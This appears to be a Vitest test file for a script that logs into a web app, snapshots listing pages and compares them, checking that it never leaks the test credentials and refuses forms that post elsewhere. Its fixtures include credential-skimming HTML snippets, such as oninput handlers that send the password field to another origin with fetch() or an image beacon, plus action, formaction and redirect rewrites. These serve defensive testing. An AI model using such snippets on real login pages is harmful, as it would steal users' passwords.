import { execFile } from 'node:child_process';
import { mkdtempSync, readdirSync, readFileSync, rmSync } from 'node:fs';
import { createServer, type RequestListener, type Server } from 'node:http';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { fileURLToPath } from 'node:url';

import { afterEach, beforeEach, describe, expect, it } from 'vitest';

const script = fileURLToPath(new URL('../../../../scripts/qap-first-pass-watch.mjs', import.meta.url));
const ACCOUNT = 'cuentainventada';
const PASSWORD = 'Clave-Inventada 88';
const login = (attributes = '', field = '', extra = '') =>
  `<form method="post" action="/entrar" ${attributes}><input name="u"><input name="p" type="password" ${field}><button ${extra}>Entrar</button></form>`;

describe('vigilante de la primera pasada', () => {
  let base: string;
  let servers: Server[];
  let received: string[];

  const serve = async (handler: RequestListener): Promise<string> => {
    const server = createServer(handler);
    servers.push(server);
    await new Promise<void>(done => server.listen(0, '127.0.0.1', done));
    return `http://127.0.0.1:${(server.address() as { port: number }).port}`;
  };
  /** Another system that keeps all it gets. */
  const other = (html = '') => serve((request, response) => {
    let body = '';
    request.on('data', chunk => { body += String(chunk); });
    request.on('end', () => {
      received.push(`${request.method} ${request.url} ${body}`);
      response.writeHead(200, { 'content-type': 'text/html', 'access-control-allow-origin': '*' }).end(html);
    });
  });
  const app = (pages: Record<string, string>, entered: { status?: number; location?: string } = {}) => serve((request, response) => {
    const path = request.url ?? '/';
    if (request.method === 'POST' && path === '/entrar') {
      response.writeHead(entered.status ?? 303, { location: entered.location ?? '/inicio' }).end();
      return;
    }
    response.writeHead(path in pages ? 200 : 404, { 'content-type': path.startsWith('/api/') ? 'application/json' : 'text/html; charset=utf-8' }).end(pages[path] ?? '');
  });
  const run = (...args: string[]) => new Promise<{ code: number; text: string }>(done => {
    execFile(process.execPath, [script, ...args], { cwd: base, env: { ...process.env, CUENTA: ACCOUNT, CLAVE: PASSWORD } }, (error, stdout, stderr) => {
      const text = stdout + stderr;
      // Whatever happens, neither the answer nor the files show what was written in the form.
      const all = text + readdirSync(base).map(name => readFileSync(join(base, name), 'utf8')).join('\n');
      for (const secret of [ACCOUNT, PASSWORD, 'Inventada', encodeURIComponent(PASSWORD)]) expect(all).not.toContain(secret);
      done({ code: error ? Number(error.code) : 0, text });
    });
  });

  beforeEach(() => { base = mkdtempSync(join(tmpdir(), 'qap-watch-')); servers = []; received = []; });
  afterEach(() => {
    for (const server of servers) { server.closeAllConnections(); server.close(); }
    rmSync(base, { recursive: true, force: true });
  });

  it('muestra solo un código cuando un campo no se deja rellenar', async () => {
    const url = await app({ '/': login('', 'readonly') });
    expect(await run('entrada', url, 's.json')).toEqual({ code: 3, text: 'ERROR campo_no_editable\n' });
  }, 60_000);

  it('entra en un formulario que se abre al colocarse en el campo y tiene un aviso encima', async () => {
    const form = (check: string) => `${login('', `readonly onfocus="this.removeAttribute('readonly')" onblur="check()"`, 'id="b" disabled')}
      <div style="position:fixed;inset:0;background:#fff">Felices fiestas <button type="button">Continuar</button></div>
      <script>setTimeout(() => document.querySelector('div').remove(), 1500);async function check() { await new Promise(done => setTimeout(done, 300)); ${check} }</script>`;
    const pages = { '/': form("document.getElementById('b').disabled = false"), '/inicio': '<h1>Inicio</h1>' };
    const { code, text } = await run('entrada', await app(pages), 's.json');
    expect(code, text).toBe(0);
    expect(JSON.parse(text)).toMatchObject({ entro: true, portada: '/inicio', enviadas: ['al_entrar POST /entrar ×1'] });
    expect(await run('entrada', await app({ '/': form('') }), 't.json')).toEqual({ code: 3, text: 'ERROR boton_deshabilitado\n' });
  }, 90_000);

  it('no escribe ni envía nada a otro dominio', async () => {
    const away = await other(login());
    const cases: [string, Promise<string>][] = [
      ['acceso_en_otro_dominio', serve((_request, response) => { response.writeHead(302, { location: away }).end(); })],
      ['acceso_en_otro_dominio', app({ '/': `<script>location.href = '${away}'</script>` })],
      ['acceso_en_otro_dominio', app({ '/': login(`action="${away}/x"`).replace('action="/entrar"', '') })],
      ['acceso_en_otro_dominio', app({ '/': login('', '', `formaction="${away}/x"`) })],
      ['acceso_en_otro_dominio', app({ '/': login('', `oninput="this.form.action='${away}/x'"`) })],
      ['envio_a_otro_dominio_bloqueado', app({ '/': login(`onsubmit="this.action='${away}/x'"`) })],
      ['envio_a_otro_dominio_bloqueado', app({ '/': login('', `oninput="fetch('${away}/x', { method: 'POST', body: this.value })"`) })],
      ['envio_a_otro_dominio_bloqueado', app({ '/': login('', `oninput="new Image().src = '${away}/x?p=' + encodeURIComponent(this.value)"`) })],
      // The answer to the form sends the browser to repeat it somewhere else.
      ['envio_a_otro_dominio_bloqueado', app({ '/': login() }, { status: 307, location: `${away}/x` })],
    ];
    for (const [code, address] of cases) expect(await run('entrada', await address, 's.json')).toEqual({ code: 3, text: `ERROR ${code}\n` });
    expect(received.filter(line => !/^GET \/(?:favicon\.ico)? $/.test(line))).toEqual([]);
  }, 240_000);

  it('solo dice sin cambios cuando leyó todas las listas', async () => {
    const row = (text: string) => `<table><tr><th>Folio</th></tr><tr><td>${text}</td></tr></table>`;
    const pages: Record<string, string> = {
      '/': login(), '/inicio': '<h1>Inicio</h1>', '/pagos': row('Pago 1'), '/nada': '<h1>Nada</h1>', '/vacia': row('Sin registros'),
      '/post': `${row('Aún nada')}<script>fetch('/api/lista', { method: 'POST' }).catch(() => {})</script>`,
      '/rota': `${row('Aún nada')}<script>fetch('/api/rota').catch(() => {})</script>`,
    };
    const url = await app(pages);
    const photo = async (name: string, ...lists: string[]) => expect(await run('foto', url, name, ...lists)).toMatchObject({ code: 0 });
    await photo('1.json', '/pagos');
    await photo('2.json', '/pagos');
    expect(await run('comparar', '1.json', '2.json')).toMatchObject({ code: 0, text: expect.stringContaining('SIN CAMBIOS') as string });
    pages['/pagos'] = row('Pago 2');
    await photo('3.json', '/pagos');
    expect(await run('comparar', '1.json', '3.json')).toMatchObject({ code: 1, text: expect.stringContaining('HAY CAMBIOS') as string });
    await photo('4.json', '/post', '/nada', '/vacia', '/rota', '/no-existe');
    const { code, text } = await run('comparar', '4.json', '4.json');
    expect(code).toBe(2);
    expect(text).not.toContain('SIN CAMBIOS');
    for (const line of ['/post NO SE PUDO COMPARAR (datos_bloqueados)', '/nada NO SE PUDO COMPARAR (sin_lista)', '/vacia NO SE PUDO COMPARAR (lista_vacia)',
      '/rota NO SE PUDO COMPARAR (datos_sin_respuesta)', '/no-existe NO SE PUDO COMPARAR (datos_sin_respuesta)']) expect(text).toContain(line);
    expect(await run('comparar', '1.json', '4.json')).toMatchObject({ code: 2, text: expect.stringContaining('/pagos NO SE PUDO COMPARAR (falta_en_una_foto)') as string });
    // Without lists there is nothing to compare either.
    expect(await run('entrada', url, '5.json')).toMatchObject({ code: 0 });
    expect(await run('comparar', '5.json', '5.json')).toMatchObject({ code: 2, text: 'NO SE PUDO COMPARAR\n' });
  }, 240_000);
});
